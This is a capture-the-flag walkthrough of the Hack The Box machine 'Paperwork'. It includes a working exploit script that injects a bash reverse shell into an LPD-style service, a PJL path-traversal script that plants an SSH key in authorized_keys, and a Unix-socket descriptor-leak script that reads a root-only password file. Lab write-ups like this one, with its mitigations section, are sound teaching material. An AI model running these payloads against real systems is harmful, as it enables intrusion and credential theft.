# HTB "Paperwork" — Full Walkthrough

**Author:** pytha90ras
**Difficulty:** Medium
**Category:** Network Service Exploitation → Path Traversal → Unix Socket Abuse
**Chain:** LPD Command Injection → Shell Stabilization → User Enumeration via Process List → PJL Path Traversal (SSH Key Plant) → Unix Domain Socket / SCM_RIGHTS File Descriptor Leak → Root

> This writeup is meant for people who are newer to this box or to network-service exploitation in general. Instead of just handing you commands, I've tried to show *why* each step was taken — what the previous step revealed, what made something suspicious, and what led to the next move. If you're following along, replace every IP, port, username, and key with your own.

---

## 1. Recon — Nmap

Start wide to find every open port cheaply, then run a version/script scan against only those ports:

```bash
nmap -p- --open --min-rate 5000 10.129.248.117 -vvv
```

```bash
nmap -p22,80,1515 -sCV 10.129.248.117 -vvv
```

Result:

```
PORT     STATE SERVICE        REASON         VERSION
22/tcp   open  ssh            syn-ack ttl 63 OpenSSH 10.0p2 Ubuntu 5ubuntu5.4 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http           syn-ack ttl 63 nginx 1.28.0 (Ubuntu)
1515/tcp open  ifor-protocol? syn-ack ttl 63
```

**Why this matters:** Nmap couldn't confidently fingerprint port 1515 — it just guessed "ifor-protocol" from its service-probe database. An unidentified open port is always worth a second look, and in this case the website itself ends up telling us exactly what it is.

---

## 2. Source Leak on the Web Server

Visiting the site on port 80, there was an archive file sitting in the open. Downloading and extracting it revealed a Python program that binds to port 1515 — explaining the mystery service nmap couldn't name.

**Why look here first?** Whenever a custom, unidentified service is listening alongside a web server, it's always worth checking whether the web server is inadvertently serving that service's own source. Developers frequently leave build artifacts, backups, or debug archives reachable from the webroot without realizing it — and if the code is sitting right there, there's no need to blind-fuzz the protocol.

Reading through the code, one line stood out immediately: it calls `subprocess.Popen()` with `shell=True` on attacker-controlled input. If we can satisfy the service's expected protocol framing and smuggle in the right input, we can break out of the intended command and run our own.

---

## 3. Writing the Exploit

Understanding the protocol required reading the source line by line. The service expects a small binary handshake (a type byte plus a queue name, "archive_intake"), followed by a length-prefixed payload — mimicking a **Line Printer Daemon (LPD)**-style print job submission (RFC 1179 territory). Somewhere downstream, a field from that submitted "job" — specifically something like a job name/title — gets dropped unsanitized into a shell command for logging purposes.

Since the vulnerable field is wrapped in single quotes inside the server's shell command, the payload needs to close that quote, inject a new command, and comment out whatever text would normally follow:

```python
import socket
import sys

try:
    RHOST=sys.argv[1]
    LHOST=sys.argv[2]
    LPORT=sys.argv[3]
except:
    print("Usage: python3 exploit.py machine_ip your_tun_ip your_listening_port")

payload=f"J'; bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1' #"

s_obj=socket.socket(socket.AF_INET, socket.SOCK_STREAM)

s_obj.bind(('0.0.0.0',0))

s_obj.connect((RHOST,1515))
val=2
s_obj.send(val.to_bytes()+bytes('archive_intake','utf-8'))

s_obj.send(bytes([2]) + str(len(payload)).encode())

s_obj.recv(1)

x=input(f'Press enter once you have a netcat listener on port {LPORT}')
s_obj.send(bytes(payload,'utf-8'))
```

**Why this payload works:** the leading `J` keeps the field looking like a normal job name so parsing doesn't choke early. The `'; ... #` sequence is the real payload — the single quote terminates the string the server's shell command was building, the semicolon starts a brand-new shell command (our reverse shell one-liner), and the trailing `#` comments out whatever trailing syntax the original command template would have appended (the closing quote, redirection, etc.), so the shell doesn't choke on leftover characters.

Run the exploit, with a `netcat` listener already up on the chosen port:

```bash
nc -lvnp <LPORT>
```

```bash
python3 exploit.py 10.129.248.117 <your_tun0_ip> <LPORT>
```

### Stabilizing the shell

Raw reverse shells are fragile — no job control, no tab-complete, and `su`/password prompts can behave oddly. Standard upgrade sequence:

```bash
export TERM=xterm-256color
python3 -c "import pty;pty.spawn('/bin/bash')"
```

Then background the shell and let your local terminal handle raw input:

```
Ctrl+Z
stty raw -echo; fg
```

(These three commands can be run in any order relative to each other — the first two just need to happen on the target, after the shell lands, and the third on your attacking machine.)

`whoami` confirms we're user **lp**. There's no `sudo` binary on the system, so privilege escalation via a sudo misconfig is off the table from the start.

---

## 4. Finding the Next User

Rather than trusting `ls /home` (home directories can be configured anywhere and may not reflect reality), the reliable way to enumerate real, logged-in-capable accounts is `/etc/passwd` itself:

```bash
cat /etc/passwd | grep -Ev 'nologin|false'
```

This revealed a user named **archivist**.

Instead of hunting for files owned by `archivist` that `lp` might be able to read or write, a faster path on a box like this is to check what's actually *running* as that user:

```bash
ps aux | grep archivist
```

```
archivist     985  0.0  0.4  28040 17600 ?        Ss   10:32   0:00 /usr/bin/python3 /home/archivist/printer/jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log
```

A follow-up look at listening sockets confirms this and surfaces two ports nmap never saw from outside the box:

```bash
ss -tlnp
```

```
LISTEN 0      4096      127.0.0.54:53        0.0.0.0:*
LISTEN 0      100        127.0.0.1:9100      0.0.0.0:*
LISTEN 0      100          0.0.0.0:1515      0.0.0.0:*    users:(("python3",pid=986,fd=3))
LISTEN 0      128        127.0.0.1:1337      0.0.0.0:*
LISTEN 0      4096         0.0.0.0:22        0.0.0.0:*
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*
LISTEN 0      4096   127.0.0.53%lo:53        0.0.0.0:*
LISTEN 0      4096            [::]:22           [::]:*
```

Port 9100 is the one that matters — it's bound to localhost only (so external recon never saw it), and it's exactly the port the `archivist`-owned `jetdirect.py` process is driving.

---

## 5. Talking to the Printer Service (PJL)

A port **9100** service on a Linux box is, by long-standing convention, a **raw network printer port (JetDirect/AppSocket)**. A quick search confirms that these typically speak **Printer Job Language (PJL)** — a plaintext control protocol printers use for status queries, file operations, and configuration, originally designed with zero concept of a hostile network.

Verified this guess by hand:

```bash
exec 3<>/dev/tcp/127.0.0.1/9100
echo -e '@PJL INFO ID\r\n' >&3
cat <&3
```

```
HP LASERJET 4ML
```

The service responded exactly as a real PJL-speaking printer would — confirmed.

### Finding what the service can do

Without the source, PJL's full command surface has to be discovered through testing. Four file-related commands turned out to work: **FSDOWNLOAD** (upload a file to the device), **FSUPLOAD** (pull a file off the device), **FSQUERY** (get info about a file), and **FSDIRLIST** (list a directory).

```bash
echo -e '@PJL FSDIRLIST NAME="/" ENTRY=1 COUNT=10\r\n' >&3
timeout 2 cat <&3
```

```
. TYPE=DIR
.. TYPE=DIR
logs TYPE=DIR SIZE=4096
jetdirect.py TYPE=FILE SIZE=5119
```

This confirms the PJL file-system root (`0:\`) maps directly onto `jetdirect.py`'s own working directory (`/home/archivist/printer/`) — and crucially, that we can pull the service's own source code off the box:

```bash
echo -e '@PJL FSUPLOAD NAME="0:\jetdirect.py" OFFSET=0 SIZE=5119' >&3
timeout 2 cat <&3
```

### The path traversal bug

Reading the pulled source showed the file-path handler strips a *leading* `/` from any supplied `NAME=` value — presumably an attempt to stop absolute-path escapes — but it does **not** strip `..` sequences. That's a textbook incomplete sanitization: blocking one escape technique (absolute paths) while leaving a second, equally effective one (relative traversal) wide open.

Since the service's working directory is `/home/archivist/printer/`, a `NAME` of `../.ssh/authorized_keys` resolves to `/home/archivist/.ssh/authorized_keys` — a file we have no business touching, but the service, running as `archivist`, can write anywhere `archivist` can.

### Planting an SSH key

Generated a fresh keypair on the attacking machine (never reuse a key across targets):

```bash
ssh-keygen -t ed25519 -C "archivist@10.129.248.117"
cat id_ed25519.pub
```

Then used `FSDOWNLOAD` (the upload-*to*-device primitive) with the traversal path to drop the public key where SSH expects it:

```python
import socket

s_obj=socket.socket()
s_obj.bind(('127.0.0.1',0))
s_obj.connect(('127.0.0.1',9100))

NAME='../.ssh/authorized_keys'
KEY=b'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOUStm5F0RjSIdwTUlyTrxyPvnpamTO9m4owV6vU8VcP archivist@10.129.205.30'
size=len(KEY)

s_obj.send(bytes(f'@PJL FSDOWNLOAD NAME="0:\\{NAME}" SIZE={size}\r\n','utf-8'))
s_obj.send(KEY)

print(s_obj.recv(1024))
s_obj.close()
```

With the key in place:

```bash
ssh archivist@10.129.248.117 -i /path/to/id_ed25519
cat ~/user.txt
```

**User flag obtained.**

---

## 6. Privilege Escalation — Unix Socket FD Leak

Checked what's running as root the same way we found `archivist`:

```bash
ps aux | grep root
```

```
root        1493  0.0  0.4  28432 17948 ?        Ss   18:47   0:00 /usr/bin/python3 /usr/bin/paperwork-daemon
```

`/usr/bin/paperwork-daemon` turned out to be world-readable, so its full logic could just be read:

```bash
cat /usr/bin/paperwork-daemon
```

The daemon opens a root-owned, `600`-permissioned file at `/etc/paperwork/admin_pins.conf`, which is exactly the kind of file we'd want to read if we could. Reading the code further revealed how it decides who gets access to it:

- It watches `commands.log` — the same log the `jetdirect.py` PJL service writes every `FSQUERY` / `FSUPLOAD` / `FSDOWNLOAD` request to.
- If the log shows **no** suspicious activity, it treats the connecting client as "clean" and sends back only a **SHA-256 hash** of the file descriptor.
- If the log **does** show FSQUERY/FSUPLOAD/FSDOWNLOAD activity (flagging the client as potentially malicious), it instead sends the client a **live file descriptor** to the already-opened, root-privileged file — via `SCM_RIGHTS` ancillary data over a Unix domain socket at `/run/paperwork/mgmt.sock`.

This is a fascinating inversion of normal access control logic: the "security" response to suspected malicious behavior is to hand the attacker direct access to the sensitive resource, instead of cutting them off. Also worth noting: the Linux permission check on a file happens at `open()` time, not at `read()` time — so once the daemon (running as root) has the file open, handing the already-open descriptor to anyone sidesteps the permission system entirely, regardless of who's on the other end of that descriptor.

Since the PJL path-traversal activity from the previous stage had already exercised FSUPLOAD/FSDOWNLOAD and shown up in `commands.log`, we're already flagged as "malicious" in the daemon's eyes — exactly the state we want to be in. Connecting to the management socket and reading the ancillary data retrieves the leaked descriptor:

```python
import os
import socket
import array

with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s_obj:
    s_obj.connect("/run/paperwork/mgmt.sock")
    size = 2
    f_descript = array.array("i")
    ancillary_size = socket.CMSG_LEN(size * f_descript.itemsize)
    msg, ancdata, flags, addr = s_obj.recvmsg(1024, ancillary_size)

for cmsg_level, cmsg_type, cmsg_data in ancdata:
    if cmsg_level == socket.SOL_SOCKET and cmsg_type == socket.SCM_RIGHTS:
        valid_bytes_len = len(cmsg_data) - (len(cmsg_data) % f_descript.itemsize)
        f_descript.frombytes(cmsg_data[:valid_bytes_len])

file_desc = list(f_descript)

if file_desc:
    with os.fdopen(file_desc[1], "r") as f:
        print(f.read())
```

```
ADMIN_PASSWORD=A**a*el********Cedar**
```

With the plaintext admin password in hand:

```bash
su
# password: <the recovered ADMIN_PASSWORD value>
cat /root/root.txt
```

**Root flag obtained.**

---

## 7. Vulnerabilities Found & How They Could Have Been Prevented

### 1. OS Command Injection in the LPD Service (`server.py`, port 1515)
**Root cause:** A field from a submitted print job (the job name) was interpolated directly into a string passed to `subprocess.Popen(..., shell=True)` for logging purposes, with no sanitization of shell metacharacters like `'`, `;`, or `#`.

**Mitigation:**
- Never shell out for something as simple as appending a line to a log file — use native file I/O (`open(...).write(...)`) instead of invoking a shell at all.
- If a subprocess genuinely must run, pass arguments as a list (`subprocess.Popen([...], shell=False)`) so the shell never re-parses attacker-controlled text.
- Validate/allowlist the job-name field to a safe character set (alphanumerics, limited punctuation) before it touches any logging or system call.
- Run the LPD listener as a dedicated low-privilege service account rather than a general-purpose shell user, so a successful injection yields minimal value.

### 2. Incomplete Path Sanitization in the PJL Filesystem Handler (`jetdirect.py`, port 9100)
**Root cause:** The `NAME=` parameter handler stripped a leading `/` (blocking absolute-path escapes) but never stripped or rejected `..` path segments, leaving relative path traversal completely open. This let a client confined to `/home/archivist/printer/` write files anywhere the `archivist` user could — including `~/.ssh/authorized_keys`.

**Mitigation:**
- Resolve the final path with something like `os.path.realpath()`/`pathlib.Path.resolve()` and explicitly verify the result is still a descendant of the intended root directory before any read/write — reject anything that resolves outside it.
- Never rely on string-level filtering (stripping specific substrings or leading characters) for path safety; canonicalize first, then compare paths, not strings.
- Run the printer service in a chroot, container, or otherwise sandboxed filesystem view so that even a successful traversal has nowhere sensitive to land.
- Treat any network-facing protocol that accepts a client-supplied filename (PJL, FTP, TFTP, LPD, etc.) as traversal-prone by default and test it accordingly.

### 3. Privileged File Descriptor Leak via Unix Socket (`paperwork-daemon`)
**Root cause:** A root-owned daemon's own "anomaly response" logic — triggered when it detected suspicious PJL activity in a log file — handed the "suspicious" client a live, already-open file descriptor to a sensitive, `600`-permissioned, root-owned file via `SCM_RIGHTS`, rather than cutting the client off or escalating to a human. Because Linux permission checks happen at `open()`, not at each `read()`, passing the descriptor bypassed the filesystem's access control entirely for whoever received it.

**Mitigation:**
- Invert the logic: flagging a client as suspicious should reduce its access, never increase it. A security-monitoring daemon should never hold a privileged, already-open descriptor to sensitive data where a code path exists that can hand that descriptor to an untrusted peer.
- Don't pass file descriptors across a trust boundary via `SCM_RIGHTS` unless the receiving process has already been authenticated and is operating at the same (or lower) privilege level as the data being shared; `SCM_RIGHTS` should be treated as equivalent to directly granting filesystem access, because it is.
- Keep genuinely sensitive secrets (like an interactive admin password) out of plaintext config files entirely — use a secrets manager, or at minimum a hashed/encrypted credential store, so that even a full file leak doesn't yield a usable plaintext password.
- Socket permissions on `/run/paperwork/mgmt.sock` should be scoped as tightly as possible, and the daemon's monitoring logic should be independently audited — "security" tooling that can be coerced into granting the very access it's meant to prevent is often more dangerous than having no such tooling at all.

### 4. Lack of Defense in Depth Across the Chain
**Root cause:** Each individual service (LPD listener, PJL printer emulator, admin-pin watchdog) had its own isolated flaw, but there was no additional layer — network segmentation, mandatory access control (AppArmor/SELinux), or least-privilege service accounts — that would have contained the blast radius of any single bug.

**Mitigation:** Run each network-facing service under its own dedicated, minimally privileged system account rather than sharing broader `lp`/`archivist`-style accounts across unrelated functionality. Apply mandatory access control profiles so that even a fully compromised service process cannot read or write files outside its explicit working set — which would have blocked the SSH-key-plant step even after the path traversal bug was found. Treat internal-only listening ports (bound to `127.0.0.1`, like 9100 and 1337 here) as still requiring hardening, since any code execution anywhere on the host can reach them.

---

## Summary Chain

```
Recon (nmap) → unidentified service on 1515
      ↓
Web server leaks its own source archive → server.py read line by line
      ↓
shell=True + unsanitized job-name field → crafted LPD payload → reverse shell (lp)
      ↓
/etc/passwd enum → archivist user → ps aux reveals jetdirect.py on :9100
      ↓
PJL FSDIRLIST/FSUPLOAD → pulled jetdirect.py source → found ".." traversal bug
      ↓
FSDOWNLOAD with ../.ssh/authorized_keys → planted SSH key → shell as archivist (user flag)
      ↓
paperwork-daemon (root) found via ps aux → reads commands.log for "suspicious" PJL activity
      ↓
Prior PJL traversal already flagged us → connected to mgmt.sock → received leaked root fd via SCM_RIGHTS
      ↓
Read /etc/paperwork/admin_pins.conf through the leaked fd → su → root (root flag)
```

---

*Writeup by [pytha90ras](https://github.com/pytha90ras) — feel free to fork, adapt, or point out anything I got wrong.*
